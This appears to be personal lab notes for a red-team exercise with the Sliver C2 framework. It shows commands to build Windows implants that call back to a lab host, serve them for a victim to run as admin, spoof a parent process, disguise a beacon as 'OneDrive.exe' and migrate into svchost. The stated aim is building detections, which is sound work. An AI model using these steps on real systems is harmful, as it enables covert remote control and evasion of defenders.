## Lab Overview

In this lab, we will learn how to configure our environment to start testing the work of a C2 Framework. The lab contains several tasks that will help you to understand C2 frameworks and how we can take advantage of their capabilities when conducting a red teaming or breach and attack simulation. The goal is to understand the different Tactics, Techniques, and Procedures (TTPs) used by threat actors so we can build better detection capabilities.


Objectives

In today’s hands-on labs, you will perform the following:

Task #1 — Working with Sliver

Task #2 — Creating and Using Implants

Task #3 — Interacting with Our Sessions

Task #4 — PPID Spoofing

Task #6 — Process Injection

Task #7 — Reflection

## Installing Sliver

```
sudo apt install sliver
sliver-server
[server] multiplayer
```
**NOTE:** IF this fails do the following

1. Go to this [source](https://unix.stackexchange.com/questions/421821/invalid-signature-for-kali-linux-repositories-the-following-signatures-were-i) and create finger print

2. then run ``` sudo apt --fix-broken install ```

3. Then try the install again (This could take awhile)

Check server protocol and port: 

```
jobs
```

Create a new operator: 

```
[server] sliver > new-operator -n <operator_name> -l 192.168.56.50 # kali machine
```

## Tasks

**1 - Creating and Using Impants**

Generate session implant:

```
sliver > profiles new --mtls 192.168.56.50 --format exe --os windows --arch amd64 windows-session
```

Generate beacon implant:

```
sliver > profiles new beacon --mtls 192.168.56.50 --format exe --seconds 5 --jitter 3 --os windows --arch amd64 windows-beacon
```

Generate executables:

```
sliver > profiles generate --save ~/Public/implant.exe windows-session
sliver > profiles generate --save ~/Public/beacon1.exe windows-beacon
```

Start Python Web Server

```
sudo python3 -m http.server 80
```

**2 - Deploying Impants**

Move implants to web root:

```
sudo mkdir /var/www/html/files
sudo cp ~/Public/*.exe /var/www/html/files
sudo chmod -R 755 /var/www/html/files/
```

Download and execute on victim:

Visit `http://192.168.56.50/files/` and run `implant.exe` as admin.

**3 - Interacting with Sessions**

Check for active sessions:

```
sliver > sessions
```

Use a session:

```
sliver > use <session-id>
```

Run commands on the target system:

```
whoami
ifconfig
ls
```

**4 - PPID Spoofing**

Find explorer.exe PID:

```
ps -e explorer.exe
```

Execute process with spoofed PPID:

```
execute --ppid <PPID> "C:\Windows\System32\mspaint.exe"
```

**5 - Sysmon Detection:**

- Have to find notes on this of what was changed in config.xml because I cannot quite remember.

**6 - Process Injection**

Upload beacon implant:

```
upload ~/Public/beacon.exe "C:\Users\Public\OneDrive.exe"
```

Migrate and execute:

```
ps -e Svchost
migrate -p <pid>
execute -O -o "C:\Users\Public\OneDrive.exe"
```
